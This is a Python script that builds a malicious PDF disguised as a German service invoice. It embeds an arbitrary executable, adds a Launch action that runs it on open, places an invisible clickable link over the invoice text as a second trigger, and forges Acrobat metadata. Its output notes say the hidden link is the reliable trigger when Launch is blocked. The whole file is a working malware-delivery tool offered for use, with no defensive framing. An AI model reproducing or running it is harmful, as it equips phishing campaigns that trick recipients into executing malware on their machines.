#!/usr/bin/env python3
# python tools/mkpdf.py payload.exe out.pdf [--rel] [--att name]
import zlib, hashlib, datetime, argparse

ap = argparse.ArgumentParser()
ap.add_argument("payload"); ap.add_argument("out")
ap.add_argument("--att", default="winbroker.exe")
ap.add_argument("--rel", action="store_true")
a = ap.parse_args()

payload = open(a.payload, "rb").read()
att = a.att
now = datetime.datetime.utcnow().strftime("%Y%m%d%H%M%S")

TEXT = b"""BT
/F1 20 Tf 56 780 Td (Rechnung Nr. 2026-4471) Tj
/F1 10 Tf 0 -24 Td (Seite 1 von 1   Zahlungsziel: 14 Tage netto) Tj
/F1 11 Tf 0 -46 Td (Leistung: Wartung und Betrieb der Netzwerkkomponenten) Tj
0 -18 Td (Zeitraum: 01.11.2026 - 30.11.2026) Tj
0 -18 Td (Position 1   Betrag: 1.234,00 EUR) Tj
0 -18 Td (Position 2   Betrag:   118,00 EUR) Tj
0 -18 Td (Summe netto: 1.352,00 EUR   USt. 19%: 256,88 EUR) Tj
0 -18 Td (Gesamtbetrag: 1.608,88 EUR) Tj
/F1 10 Tf 0 -60 Td (Die Abrechnung liegt diesem Schreiben als PDF bei.) Tj
/F1 9 Tf 0 -14 Td (Oeffnet sich das Dokument nicht selbst, bitte den Anhang pruefen.) Tj
ET"""

objs = []
def add(b):
    objs.append(b); return len(objs)

o_cat = add(None); o_pages = add(None); o_page = add(None)
o_font = add(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>")
comp = zlib.compress(TEXT)
o_cont = add(b"<< /Length %d /Filter /FlateDecode >>\nstream\n" % len(comp) + comp + b"\nendstream")

o_emb = None
if not a.rel:
    o_emb = add(("<< /Type /EmbeddedFile /Subtype /application#2Foctet-stream /Length %d "
                 "/Params << /Size %d /CheckSum <%s> /ModDate (D:%sZ) >> >>\nstream\n"
                 % (len(payload), len(payload), hashlib.md5(payload).hexdigest(), now)).encode()
                + payload + b"\nendstream")
    o_fs = add(("<< /Type /Filespec /F (%s) /UF (%s) /EF << /F %d 0 R >> >>" % (att, att, o_emb)).encode())
else:
    o_fs = add(("<< /Type /Filespec /F (%s) /UF (%s) >>" % (att, att)).encode())

o_act = add(("<< /S /Launch /F %d 0 R /Win << /O /Open /F (%s) >> >>" % (o_fs, att)).encode())
o_ann = add(("<< /Type /Annot /Subtype /Link /Rect [56 296 300 326] /Border [0 0 0] /A %d 0 R >>" % o_act).encode())
o_info = add(("<< /Title (Rechnung 2026-4471) /Author (Buchhaltung) /Subject (Abrechnung 11/2026) "
              "/Producer (Acrobat PDFMaker 24) /Creator (Acrobat 24.0) /CreationDate (D:%sZ) >>" % now).encode())

objs[o_page-1] = ("<< /Type /Page /Parent %d 0 R /MediaBox [0 0 595 842] "
                  "/Resources << /Font << /F1 %d 0 R >> >> /Contents %d 0 R /Annots [%d 0 R] >>"
                  % (o_pages, o_font, o_cont, o_ann)).encode()
objs[o_pages-1] = ("<< /Type /Pages /Kids [%d 0 R] /Count 1 >>" % o_page).encode()
objs[o_cat-1] = ("<< /Type /Catalog /Pages %d 0 R /Names << /EmbeddedFiles << /Names [(%s) %d 0 R] >> >> "
                 "/OpenAction %d 0 R >>" % (o_pages, att, o_fs, o_act)).encode()

buf = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
offs = []
for i, o in enumerate(objs, 1):
    offs.append(len(buf))
    buf += b"%d 0 obj\n" % i + o + b"\nendobj\n"
xref = len(buf)
buf += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1)
for o in offs:
    buf += b"%010d 00000 n \n" % o
buf += (b"trailer\n<< /Size %d /Root %d 0 R /Info %d 0 R >>\nstartxref\n%d\n%%%%EOF\n"
        % (len(objs) + 1, o_cat, o_info, xref))
open(a.out, "wb").write(buf)
print("wrote", a.out, len(buf))
print("note: /Launch is blocked by default in Acrobat 26H2; the /Annot link is the reliable trigger")
print("note: /Launch is blocked by default in Acrobat 26H2; the /Annot link is the reliable trigger")